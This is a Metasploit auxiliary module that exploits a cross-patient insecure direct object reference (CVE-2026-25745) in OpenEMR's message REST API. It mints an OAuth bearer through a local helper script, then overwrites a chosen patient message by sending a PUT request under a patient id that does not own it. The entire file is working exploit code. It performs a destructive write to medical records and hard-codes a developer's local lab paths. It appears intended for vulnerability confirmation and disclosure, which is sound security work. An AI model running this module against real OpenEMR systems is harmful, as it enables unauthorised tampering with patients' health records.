##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message (pnotes) REST API Cross-Patient IDOR',
        'Description' => %q{
          Insecure direct object reference (CWE-639) in the OpenEMR message REST API prior to 8.0.0.
          MessageService::update() runs "UPDATE pnotes SET ... WHERE id = :mid" keyed ONLY on the
          message id, ignoring the :pid in the route PUT /api/patient/:pid/message/:mid. An
          authenticated API user with the patients/notes ACL can therefore modify ANY patient's
          message by its id, supplying an unrelated patient id in the URL. This module self-mints an
          OAuth bearer and updates a target message id through a NON-owning patient path with a
          benign marker, confirming the cross-patient write. DESTRUCTIVE write against the seeded
          target message - wrap in a DB snapshot/restore (an operator seeds a throwaway note under a
          different patient and restores it after).
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-25745']],
        'DisclosureDate' => '2026-02-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS, CONFIG_CHANGES]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('APIBASE', [true, 'REST API base path', '/apis/default']),
        OptString.new('USERNAME', [true, 'OpenEMR username (patients/notes ACL)', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('OAUTHHOST', [true, 'Host for the OAuth flow (must match site_addr_oath)', 'localhost']),
        OptString.new('PYTHON', [true, 'Python interpreter with playwright', '/home/rezwan/openemr-lab/.amender-bvenv/bin/python']),
        OptString.new('HELPER', [true, 'Path to oauth_login.py bearer helper', '/home/rezwan/openemr-lab/src/oauth_login.py']),
        OptInt.new('MID', [true, 'Target message (pnotes) id to tamper (owned by another patient)', 1]),
        OptString.new('PIDPATH', [true, 'A non-owning patient id to place in the URL path', '1']),
        OptString.new('BEARER', [false, 'Optional pre-minted OAuth token (skips the helper)', ''])
      ]
    )
  end

  SCOPE = 'openid offline_access api:oemr user/message.read user/message.write user/patient.read'.freeze
  MARKER = 'AMNDR25745-XPATIENT-TAMPER'.freeze

  def mint_bearer(scope)
    return datastore['BEARER'] unless datastore['BEARER'].to_s.empty?

    require 'open3'
    target = "http://#{datastore['OAUTHHOST']}:#{datastore['RPORT']}"
    cmd = [datastore['PYTHON'], datastore['HELPER'], '--target', target,
           '--user', datastore['USERNAME'], '--password', datastore['PASSWORD'],
           '--scope', scope, '--emit-token']
    print_status("Minting OAuth bearer as '#{datastore['USERNAME']}' via oauth_login.py...")
    begin
      token, err, status = ::Open3.capture3(*cmd)
    rescue StandardError => e
      print_error("Could not run OAuth helper: #{e.message}")
      return nil
    end
    unless status.success?
      print_error("OAuth helper failed (exit #{status.exitstatus}): #{err.to_s.strip[0, 300]}")
      return nil
    end
    token = token.to_s.strip
    return nil if token.empty?

    print_good("Bearer minted (#{token.length} chars)")
    token
  end

  def run
    bearer = mint_bearer(SCOPE)
    return if bearer.nil?

    body = JSON.generate({ 'body' => MARKER, 'title' => 'AMNDR25745', 'groupname' => 'Default',
                           'message_status' => 'New', 'from' => 'admin', 'to' => 'admin' })
    res = send_request_cgi(
      'method' => 'PUT',
      'uri' => normalize_uri(datastore['TARGETURI'], datastore['APIBASE'], 'api', 'patient',
                             datastore['PIDPATH'], 'message', datastore['MID'].to_s),
      'headers' => { 'Authorization' => "Bearer #{bearer}" },
      'ctype' => 'application/json',
      'data' => body
    )
    unless res
      print_error('No response from message PUT')
      return
    end

    rbody = res.body.to_s
    print_status("PUT #{datastore['APIBASE']}/api/patient/#{datastore['PIDPATH']}/message/#{datastore['MID']} (non-owning pid) -> HTTP #{res.code}")
    print_status("response: #{rbody[0, 160]}")

    # 200 => route reached + ACL+scope ok + update executed WHERE id=mid regardless of URL pid.
    accepted = res.code == 200 && !rbody.downcase.include?('unauthorized') && !rbody.downcase.include?('error occurred')
    marker_echoed = rbody.include?(MARKER)

    if accepted
      print_good('CVE-2026-25745 confirmed - message update accepted for a message id supplied under ' \
                 'a NON-owning patient path (UPDATE pnotes ... WHERE id=mid ignores pid). Cross-patient ' \
                 'IDOR (CWE-639).' + (marker_echoed ? ' Marker reflected in the updated record.' : ''))
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'message REST API cross-patient update by id (IDOR)')
    else
      print_error("Not confirmed (HTTP #{res.code}; check scope/ACL/MID)")
    end
  end
end
